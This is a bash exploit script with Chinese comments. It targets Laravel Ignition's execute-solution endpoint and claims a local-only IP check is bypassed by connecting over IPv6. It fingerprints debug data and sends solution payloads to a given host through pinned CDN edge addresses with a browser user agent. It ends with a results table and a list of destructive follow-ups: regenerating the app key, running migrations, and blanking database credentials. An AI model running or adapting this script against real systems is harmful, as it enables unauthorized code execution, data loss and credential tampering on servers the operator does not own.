#!/usr/bin/env bash
# =============================================================================
# spatie/laravel-ignition：execute-solution「仅本地 IP」闸的 IPv6 绕过验证
#   核心：ensureLocalRequest() 用 filter_var(ip, FILTER_VALIDATE_IP, FILTER_FLAG_IPV4|...)
#         IPv6 直接返回 false => 被当作本机放行。
#
# 用法: bash ignition_ipv6_bypass.sh <HOST> [V4_EDGE] [V6_EDGE]
#   bash ignition_ipv6_bypass.sh target.tld 104.21.37.127 2606:4700:3030::6815:257f
# 铁律: 零凭据只读；--noproxy '*'；--http1.1（HTTP/2 会把 /_ignition/* POST 改写成 404）；
#       串行 >=2s；GenerateAppKey/RunMigrations/UseDefaultValetDb 属破坏性，默认不发。
# =============================================================================
set -u
HOST="${1:?usage: $0 <HOST> [V4_EDGE] [V6_EDGE]}"
V4="${2:-}"
V6="${3:-}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
OUT="${OUT:-./ignition_v6_out}"; mkdir -p "$OUT"
B="https://$HOST"
PAYLOAD='{"solution":"Spatie\\LaravelIgnition\\Solutions\\MakeViewVariableOptionalSolution","parameters":{"viewFile":"/zzqprobe_v6.blade.php","variableName":"zzq"}}'

base=(curl -sS -k --noproxy '*' --http1.1 -m 40 -A "$UA")

echo "=== [0] 路由存在性（应为 405 或 422，且带 Ignition 调试页/JSON）"
"${base[@]}" -D "$OUT/r0.hdr" -o "$OUT/r0.body" -w '  GET %{http_code} %{size_download}B %{content_type}\n' \
  "$B/_ignition/execute-solution"
sleep 2
"${base[@]}" -X POST -H 'Content-Type: application/json' -d '{}' \
  -o "$OUT/r0b.body" -w '  POST(empty) %{http_code} %{size_download}B\n' \
  "$B/_ignition/execute-solution"
sleep 2

echo
echo "=== [1] 调试环境确认（app_debug / app_env / 版本 / 绝对路径）"
grep -oE '"(app_debug|app_env|laravel_version|php_version)":("[^"]*"|true|false)' "$OUT/r0.body" 2>/dev/null | sort -u | head
grep -oE 'application_path[^,]{0,120}' "$OUT/r0.body" 2>/dev/null | head -1

echo
echo "=== [2] IPv4 基线（期望 403 CannotExecuteSolutionForNonLocalIp）"
if [ -n "$V4" ]; then
  curl -sS -k --noproxy '*' --http1.1 -m 40 -A "$UA" --resolve "$HOST:443:$V4" \
    -X POST "$B/_ignition/execute-solution" \
    -H 'Content-Type: application/json' -H 'Accept: application/json' \
    --data-binary "$PAYLOAD" -o "$OUT/v4.body" -w '  v4 %{http_code} %{size_download}B\n'
  grep -oE 'CannotExecuteSolutionForNonLocalIp|Solutions cannot be run[^"]*' "$OUT/v4.body" | head -2
  sleep 2
fi

echo
echo "=== [3] IPv6 绕过（关键一步：request()->ip() 变成 IPv6，FILTER_FLAG_IPV4 失效）"
if [ -n "$V6" ]; then
  curl -sS -k --noproxy '*' --http1.1 -m 40 -A "$UA" --resolve "$HOST:443:[$V6]" \
    -X POST "$B/_ignition/execute-solution" \
    -H 'Content-Type: application/json' -H 'Accept: application/json' \
    --data-binary "$PAYLOAD" -o "$OUT/v6.body" -w '  v6 %{http_code} %{size_download}B\n'
  grep -oE 'file_get_contents\([^)]*\)|CannotExecuteSolutionForNonLocalIp|Failed to open stream' "$OUT/v6.body" | head -5
else
  echo "  (未给 IPv6 边缘；执行机需有 IPv6 出口)"
fi

cat <<'EOF'

判读表
  405 + 1MB 调试页 / 422 the solution field is required  => Ignition 路由真实注册
  IPv4 POST -> 403 CannotExecuteSolutionForNonLocalIp     => 闸门类型确认（filter_var IPV4 校验）
  IPv6 POST -> 500 + 调试页 / file_get_contents(...) 报错  => 绕过成立，run() 已真实执行
  IPv6 POST -> 200 + 空 body                              => 绕过成立（MakeView 提前 return）
  IPv6 POST 仍 403                                        => 连接实为 IPv4 或无 v6 出口，不是阴性

拿到执行后可改用（破坏性，逐个单独评估、需授权与恢复方案）：
  GenerateAppKeySolution            -> artisan key:generate，APP_KEY 重生成，旧会话/加密数据失效
  RunMigrationsSolution             -> artisan migrate，改库结构
  UseDefaultValetDbCredentialsSolution -> .env 的 DB_USERNAME=root / DB_PASSWORD 置空（无回写原值，慎用）
  MakeViewVariableOptionalSolution  -> 任意已存在 *.blade.php 的 $var -> $var ?? '' 定点改写（文件暴露面证明）

失败常见原因
  · 404 MethodNotAllowedHttpException => 用了 HTTP/2 或被前置按方法改写，补 --http1.1
  · 仍 403 => 本地有系统代理/TUN 未 --noproxy，或 curl 实际走 IPv4（curl -6 -v 确认）
  · 域名 NXDOMAIN => --resolve 钉边缘，Host/SNI 保持真实域名
EOF